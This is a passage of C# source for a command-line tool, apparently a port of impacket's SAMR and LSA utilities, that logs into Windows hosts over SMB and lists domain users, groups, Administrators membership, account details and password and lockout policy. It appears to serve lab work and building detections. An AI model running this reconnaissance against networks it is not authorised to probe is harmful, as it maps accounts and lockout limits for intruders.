        // Domain general info via samr SamrQueryInformationDomain level 2 (DomainGeneralInformation):
        // server role/state and live user/group/alias object counts — the quick domain-size recon.
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        SamrDomainGeneral info = Samr.QueryDomainGeneralInfo(pipe, dom.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (!info.Success)
        {
            Console.Error.WriteLine($"QueryInformationDomain(General) failed: 0x{info.Status:X8}");
            return 1;
        }

        Console.WriteLine($"Domain general info for {accountDomain} ({sid}) on {host}:");
        Console.WriteLine($"  DomainName:   {info.DomainName}");
        Console.WriteLine($"  ServerRole:   {info.ServerRoleText}");
        Console.WriteLine($"  ServerState:  {info.ServerStateText}");
        Console.WriteLine($"  UAS-compat:   {info.UasCompatibilityRequired}");
        Console.WriteLine($"  Users:        {info.UserCount}");
        Console.WriteLine($"  Groups:       {info.GroupCount}");
        Console.WriteLine($"  Aliases:      {info.AliasCount}");
        if (!string.IsNullOrEmpty(info.OemInformation))
        {
            Console.WriteLine($"  OemInfo:      {info.OemInformation}");
        }

        return 0;
    }

    case "rpc-aliasmem":
    {
        // Alias (local group) membership via samr SamrOpenAlias (opnum 27) + SamrGetMembersInAlias
        // (opnum 33), against the BUILTIN domain where the well-known aliases live. Resolves the
        // member SIDs to names via lsat. Defaults to Administrators (RID 544).
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-aliasmem <[domain/]user[:password]@host> [alias-name|rid] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string aliasArg = args.Length > ci ? args[ci++] : "Administrators";
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        // Open the BUILTIN domain (S-1-5-32) directly — that's where the well-known aliases live.
        var builtinSid = new SamrSid(1, new byte[] { 0, 0, 0, 0, 0, 5 }, new uint[] { 32 });
        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, builtinSid);

        // Resolve the alias argument (name or RID) to a RID via the BUILTIN alias list.
        SamrEnumResult aliases = Samr.EnumerateAliases(pipe, dom.Handle);
        uint rid;
        if (!uint.TryParse(aliasArg, out rid))
        {
            SamrRidEntry? match = aliases.Entries.FirstOrDefault(
                a => string.Equals(a.Name, aliasArg, StringComparison.OrdinalIgnoreCase));
            if (match is null)
            {
                Console.Error.WriteLine($"Alias '{aliasArg}' not found in BUILTIN. Available: {string.Join(", ", aliases.Entries.Select(a => a.Name))}");
                Samr.CloseHandle(pipe, dom.Handle);
                Samr.CloseHandle(pipe, server.Handle);
                pipe.Close();
                client.TreeDisconnect(ipc.TreeId);
                return 1;
            }
            rid = match.Rid;
        }

        string aliasName = aliases.Entries.FirstOrDefault(a => a.Rid == rid)?.Name ?? aliasArg;

        SamrHandleResult alias = Samr.OpenAlias(pipe, dom.Handle, rid);
        if (!alias.Success)
        {
            Console.Error.WriteLine($"OpenAlias(RID {rid}) failed: 0x{alias.ReturnCode:X8}");
            Samr.CloseHandle(pipe, dom.Handle);
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        (IReadOnlyList<SamrSid> members, uint status) = Samr.GetMembersInAlias(pipe, alias.Handle);
        Samr.CloseHandle(pipe, alias.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();

        if (status != 0)
        {
            Console.Error.WriteLine($"GetMembersInAlias failed: 0x{status:X8}");
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        // Resolve the member SIDs to domain\name via lsat on a fresh lsarpc pipe.
        var names = new Dictionary<string, string>();
        if (members.Count > 0)
        {
            DcerpcPipe lsa = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
            lsa.Bind(DcerpcInterface.Lsarpc);
            ScHandleResult policy = Lsarpc.OpenPolicy2(lsa);
            if (policy.Success)
            {
                var sidStrings = members.Select(m => m.ToString()).ToList();
                foreach (LsaResolvedSid resolved in Lsat.LookupSids(lsa, policy.Handle, sidStrings))
                {
                    string label = string.IsNullOrEmpty(resolved.Domain)
                        ? resolved.Name
                        : $"{resolved.Domain}\\{resolved.Name}";
                    if (!string.IsNullOrEmpty(label))
                    {
                        names[resolved.InputSid] = label;
                    }
                }
                Lsarpc.Close(lsa, policy.Handle);
            }
            lsa.Close();
        }

        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"BUILTIN\\{aliasName} (RID {rid}) on {host} — {members.Count} members:");
        foreach (SamrSid m in members)
        {
            string sid = m.ToString();
            string label = names.TryGetValue(sid, out string? n) ? $"  {n}" : string.Empty;
            Console.WriteLine($"  {sid}{label}");
        }

        return 0;
    }

    case "rpc-samrdump":
    {
        // Faithful port of impacket examples/samrdump.py: the full SAMR recon dump in one run —
        // connect, open the account domain, then print the domain's general info, password/lockout
        // policy, every user (display info) and every group. Chains the already-validated SAMR
        // calls into the single labelled sequence a SOC wants for behavioral detection.
        Creds sd = Creds.ResolveOrExit(args, 1, "usage: rpc-samrdump <[domain/]user[:password]@host> [port]");
        string host = sd.Host;
        string domain = sd.DomainOrEmpty;
        int port = args.Length > sd.NextIndex ? int.Parse(args[sd.NextIndex]) : 445;

        static string Days(double? d) => d is null ? "none" : $"{d.Value:0.##} days";

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, sd.User, sd.PasswordOrEmpty);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;

        Console.WriteLine($"=== SAMR dump of {host} ===");
        Console.WriteLine($"SAM domains: {string.Join(", ", domains.Entries.Select(d => d.Name))}");
        Console.WriteLine();

        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.Error.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);

        // --- domain general info ---
        SamrDomainGeneral gi = Samr.QueryDomainGeneralInfo(pipe, dom.Handle);
        Console.WriteLine($"Domain: {accountDomain}  ({sid})");
        if (gi.Success)
        {
            Console.WriteLine($"  Role: {gi.ServerRoleText}   Users: {gi.UserCount}  Groups: {gi.GroupCount}  Aliases: {gi.AliasCount}");
            if (!string.IsNullOrEmpty(gi.OemInformation))
            {
                Console.WriteLine($"  Server: {gi.OemInformation}");
            }
        }

        // --- password / lockout policy ---
        SamrPasswordPolicy pw = Samr.QueryPasswordPolicy(pipe, dom.Handle);
        SamrLockoutPolicy lk = Samr.QueryLockoutPolicy(pipe, dom.Handle);
        bool complex = (pw.PasswordProperties & 0x1) != 0;
        Console.WriteLine("  Password policy:");
        Console.WriteLine($"    Min length {pw.MinPasswordLength}, history {pw.PasswordHistoryLength}, complexity {complex}");
        Console.WriteLine($"    Max age {Days(Samr.RelativeTimeToDays(pw.MaxPasswordAge))}, min age {Days(Samr.RelativeTimeToDays(pw.MinPasswordAge))}");
        Console.WriteLine($"    Lockout threshold {(lk.LockoutThreshold == 0 ? "none" : lk.LockoutThreshold.ToString())}, duration {Days(Samr.RelativeTimeToDays(lk.LockoutDuration))}");
        Console.WriteLine();

        // --- users (display info) ---
        IReadOnlyList<SamrDisplayUser> users = Samr.QueryDisplayUsers(pipe, dom.Handle);
        Console.WriteLine($"Users ({users.Count}):");
        foreach (SamrDisplayUser u in users)
        {
            Console.WriteLine($"  RID {u.Rid,-6} {u.AccountName}  [{u.AccountControlText}]");
            if (!string.IsNullOrEmpty(u.AdminComment))
            {
                Console.WriteLine($"         {u.AdminComment}");
            }
        }
        Console.WriteLine();

        // --- groups (display info) ---
        IReadOnlyList<SamrDisplayGroup> groups = Samr.QueryDisplayGroups(pipe, dom.Handle);
        Console.WriteLine($"Groups ({groups.Count}):");
        foreach (SamrDisplayGroup g in groups)
        {
            Console.WriteLine($"  RID {g.Rid,-6} {g.AccountName}");
        }

        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-userpwpol":
    {
        // The effective password policy for one account via samr
        // SamrGetUserDomainPasswordInformation (opnum 44) — the precheck changepasswd.py runs.
        string _u = $"usage: {args[0]} <[domain/]user[:password]@host> <target-user> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, _u);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(_u); return 2; }
        string targetUser = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        SamrNameMapping resolved = Samr.LookupNames(pipe, dom.Handle, new[] { targetUser })[0];
        if (!resolved.Resolved)
        {
            Console.WriteLine($"User '{targetUser}' not found in {accountDomain} (SID_NAME_USE={resolved.UseName}).");
            Samr.CloseHandle(pipe, dom.Handle);
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, resolved.Rid);
        (ushort minLen, uint props, uint status) = Samr.GetUserDomainPasswordInformation(pipe, uh.Handle);
        Samr.CloseHandle(pipe, uh.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        if (status != 0)
        {
            Console.Error.WriteLine($"SamrGetUserDomainPasswordInformation failed: 0x{status:X8}");
            return 1;
        }

        Console.WriteLine($"Password policy for {accountDomain}\\{targetUser} (RID {resolved.Rid}):");
        Console.WriteLine($"  Minimum length      : {minLen}");
        Console.WriteLine($"  Password properties : 0x{props:x8}");
        Console.WriteLine($"    complexity required : {(props & 0x1) != 0}");
        Console.WriteLine($"    store cleartext     : {(props & 0x10) != 0}");
        return 0;
    }

    case "rpc-userinfo":
    {
        // Per-user detail via samr SamrQueryInformationUser2 class 21 (SAMPR_USER_ALL_INFORMATION) —
        // the account record samrdump prints: timestamps, account-control flags, counters.
        string _u = $"usage: {args[0]} <[domain/]user[:password]@host> <target-user> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, _u);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(_u); return 2; }
        string targetUser = args[ci++];
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);

        // Resolve the target name -> RID directly via SamrLookupNamesInDomain (one RPC)
        // instead of walking the whole user enumeration.
        SamrNameMapping resolved = Samr.LookupNames(pipe, dom.Handle, new[] { targetUser })[0];
        if (!resolved.Resolved)
        {
            Console.WriteLine($"User '{targetUser}' not found in {accountDomain} (SID_NAME_USE={resolved.UseName}).");
            Samr.CloseHandle(pipe, dom.Handle);
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult uh = Samr.OpenUser(pipe, dom.Handle, resolved.Rid);
        SamrUserAll d = Samr.QueryUserAllInfo(pipe, uh.Handle);

        static string Ft(DateTime? t) => t is null ? "(never)" : t.Value.ToString("yyyy-MM-dd HH:mm:ss 'UTC'");

        Console.WriteLine($"User detail for {accountDomain}\\{d.UserName} (RID {d.UserId}):");
        if (!string.IsNullOrEmpty(d.FullName))    Console.WriteLine($"  Full name          : {d.FullName}");
        if (!string.IsNullOrEmpty(d.AdminComment)) Console.WriteLine($"  Description        : {d.AdminComment}");
        Console.WriteLine($"  Primary group RID  : {d.PrimaryGroupId}");
        Console.WriteLine($"  Account control    : 0x{d.UserAccountControl:X8} [{d.AccountFlagsText}]");
        Console.WriteLine($"  Bad password count : {d.BadPasswordCount}");
        Console.WriteLine($"  Logon count        : {d.LogonCount}");
        Console.WriteLine($"  Password last set  : {Ft(Samr.FileTimeToUtc(d.PasswordLastSet))}");
        Console.WriteLine($"  Password must chg  : {Ft(Samr.FileTimeToUtc(d.PasswordMustChange))}");
        Console.WriteLine($"  Last logon         : {Ft(Samr.FileTimeToUtc(d.LastLogon))}");
        Console.WriteLine($"  Account expires    : {Ft(Samr.FileTimeToUtc(d.AccountExpires))}");

        // Group memberships via SamrGetGroupsForUser (opnum 39), with the group RIDs resolved
        // back to names via SamrLookupIdsInDomain (opnum 18) so custom groups show too.
        IReadOnlyList<SamrGroupMembership> groups = Samr.GetGroupsForUser(pipe, uh.Handle);
        Console.WriteLine($"  Group memberships  : {groups.Count}");
        if (groups.Count > 0)
        {
            uint[] groupRids = groups.Select(g => g.Rid).ToArray();
            IReadOnlyList<SamrNameMapping> names = Samr.LookupIds(pipe, dom.Handle, groupRids);
            for (int i = 0; i < groups.Count; i++)
            {
                string label = !string.IsNullOrEmpty(names[i].Name) ? names[i].Name : groups[i].GroupName;
                Console.WriteLine($"    - {label,-32} (RID {groups[i].Rid}, {groups[i].AttributesText})");
            }
        }

        Samr.CloseHandle(pipe, uh.Handle);
        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-lookuprid":
    {
        // Name -> RID resolution via samr SamrLookupNamesInDomain (opnum 17): the reverse of
        // rpc-lookupsid, and how name-based tools map accounts to RIDs before opening them.
        const string lrUsage = "usage: rpc-lookuprid <[domain/]user[:password]@host> <names-csv> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, lrUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(lrUsage); return 2; }
        string[] targets = args[ci++].Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries);
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        IReadOnlyList<SamrNameMapping> rows = Samr.LookupNames(pipe, dom.Handle, targets);

        Console.WriteLine($"Name -> RID in {accountDomain} ({sid}):");
        foreach (SamrNameMapping row in rows)
        {
            Console.WriteLine(row.Resolved
                ? $"  {row.Name,-24} RID {row.Rid,-6} {row.UseName}"
                : $"  {row.Name,-24} (unresolved: {row.UseName})");
        }

        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-lookupid":
    {
        // RID -> name resolution via samr SamrLookupIdsInDomain (opnum 18): the reverse of
        // rpc-lookuprid, and how a tool turns RIDs (e.g. from a group membership) into names.
        const string liUsage = "usage: rpc-lookupid <[domain/]user[:password]@host> <rids-csv> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, liUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        if (ci >= args.Length) { Console.Error.WriteLine(liUsage); return 2; }
        uint[] targetRids = args[ci++]
            .Split(',', StringSplitOptions.RemoveEmptyEntries | StringSplitOptions.TrimEntries)
            .Select(uint.Parse).ToArray();
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);
        if (sid is null)
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
            Samr.CloseHandle(pipe, server.Handle);
            pipe.Close();
            client.TreeDisconnect(ipc.TreeId);
            return 1;
        }

        SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
        IReadOnlyList<SamrNameMapping> rows = Samr.LookupIds(pipe, dom.Handle, targetRids);

        Console.WriteLine($"RID -> name in {accountDomain} ({sid}):");
        foreach (SamrNameMapping row in rows)
        {
            Console.WriteLine(row.Resolved
                ? $"  RID {row.Rid,-6} {row.Name,-28} {row.UseName}"
                : $"  RID {row.Rid,-6} (unresolved: {row.UseName})");
        }

        Samr.CloseHandle(pipe, dom.Handle);
        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-enumgroups":
    {
        // Domain group + alias enumeration via samr (the samrdump groups behavior):
        // SamrEnumerateGroupsInDomain (opnum 11) + SamrEnumerateAliasesInDomain (15).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);

        if (sid is not null)
        {
            SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
            SamrEnumResult groups = Samr.EnumerateGroups(pipe, dom.Handle);
            SamrEnumResult aliases = Samr.EnumerateAliases(pipe, dom.Handle);

            Console.WriteLine($"Groups in {accountDomain} ({sid}), {groups.Entries.Count}:");
            foreach (SamrRidEntry g in groups.Entries)
            {
                Console.WriteLine($"  RID {g.Rid,-6} {g.Name}");
            }

            Console.WriteLine($"Aliases in {accountDomain}, {aliases.Entries.Count}:");
            foreach (SamrRidEntry a in aliases.Entries)
            {
                Console.WriteLine($"  RID {a.Rid,-6} {a.Name}");
            }

            Samr.CloseHandle(pipe, dom.Handle);
        }
        else
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
        }

        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-passpol":
    {
        // Domain password + lockout policy via samr SamrQueryInformationDomain
        // (the enum4linux / samrdump password-policy dump).
        Creds _c = Creds.ResolveOrExit(args, 1, $"usage: {args[0]} <[domain/]user[:password]@host> [port]");
        string host = _c.Host;
        string user = _c.User;
        string password = _c.PasswordOrEmpty;
        string domain = _c.DomainOrEmpty;
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Samr.Pipe);
        pipe.Bind(DcerpcInterface.Samr);

        SamrHandleResult server = Samr.Connect(pipe);
        SamrEnumResult domains = Samr.EnumerateDomains(pipe, server.Handle);
        string accountDomain = domains.Entries.Count > 0 ? domains.Entries[0].Name : string.Empty;
        (SamrSid? sid, uint lookupRc) = Samr.LookupDomain(pipe, server.Handle, accountDomain);

        if (sid is not null)
        {
            SamrHandleResult dom = Samr.OpenDomain(pipe, server.Handle, sid);
            SamrPasswordPolicy pw = Samr.QueryPasswordPolicy(pipe, dom.Handle);
            SamrLockoutPolicy lk = Samr.QueryLockoutPolicy(pipe, dom.Handle);

            static string Days(double? d) => d is null ? "none" : $"{d.Value:0.##} days";
            bool complex = (pw.PasswordProperties & 0x1) != 0; // DOMAIN_PASSWORD_COMPLEX

            Console.WriteLine($"Password policy for {accountDomain} ({sid}) on {host}:");
            Console.WriteLine($"  Minimum password length: {pw.MinPasswordLength}");
            Console.WriteLine($"  Password history length: {pw.PasswordHistoryLength}");
            Console.WriteLine($"  Maximum password age:    {Days(Samr.RelativeTimeToDays(pw.MaxPasswordAge))}");
            Console.WriteLine($"  Minimum password age:    {Days(Samr.RelativeTimeToDays(pw.MinPasswordAge))}");
            Console.WriteLine($"  Complexity required:     {complex} (properties 0x{pw.PasswordProperties:x8})");
            Console.WriteLine($"  Lockout threshold:       {(lk.LockoutThreshold == 0 ? "none" : lk.LockoutThreshold.ToString())}");
            Console.WriteLine($"  Lockout duration:        {Days(Samr.RelativeTimeToDays(lk.LockoutDuration))}");
            Console.WriteLine($"  Lockout observation:     {Days(Samr.RelativeTimeToDays(lk.LockoutObservationWindow))}");

            Samr.CloseHandle(pipe, dom.Handle);
        }
        else
        {
            Console.WriteLine($"LookupDomain failed: 0x{lookupRc:X8}");
        }

        Samr.CloseHandle(pipe, server.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);
        return 0;
    }

    case "rpc-lookupnames":
    {
        // Name->SID recon via lsat LsarLookupNames (inverse of lookupsid).
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-lookupnames <[domain/]user[:password]@host> [names-csv] [port]");
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domain = _c.DomainOrEmpty;
        int ci = _c.NextIndex;
        string[] names = args.Length > ci ? args[ci++].Split(',') : new[] { "labuser", "Everyone", "Administrator" };
        int port = args.Length > ci ? int.Parse(args[ci]) : 445;

        using var client = new Smb2Client();
        client.Connect(host, port);
        client.Negotiate();
        Smb2LoginResult login = client.Login(domain, user, password);
        if (!login.Authenticated)
        {
            Console.Error.WriteLine($"Login failed: {NtStatus.Describe(login.Round2Status)}");
            return 1;
        }

        Smb2TreeConnectResult ipc = client.TreeConnect($@"\\{host}\IPC$");
        DcerpcPipe pipe = DcerpcPipe.Open(client, ipc.TreeId, DcerpcInterface.Lsarpc.Pipe);
        pipe.Bind(DcerpcInterface.Lsarpc);

        ScHandleResult policy = Lsarpc.OpenPolicy2(pipe);
        IReadOnlyList<LsaResolvedName> resolved = Lsat.LookupNames(pipe, policy.Handle, names);
        Lsarpc.Close(pipe, policy.Handle);
        pipe.Close();
        client.TreeDisconnect(ipc.TreeId);

        Console.WriteLine($"Name lookups on {host}:");
        foreach (LsaResolvedName r in resolved)
        {
            bool ok = r.Use != SidNameUse.Unknown && r.Use != SidNameUse.Invalid && !string.IsNullOrEmpty(r.Sid);
            Console.WriteLine($"  {r.InputName,-20} {(ok ? $"{r.Sid} ({r.Use})" : "(unresolved)")}");
        }

        return 0;
    }

    case "rpc-lookupnames2":
    {
        // Name->SID recon via lsat LsarLookupNames2 (opnum 58) — the variant modern Windows
        // clients use (adds LookupOptions + ClientRevision; EX translated-SID records).
        Creds _c = Creds.ResolveOrExit(args, 1, "usage: rpc-lookupnames2 <[domain/]user[:password]@host> [names-csv] [port]");
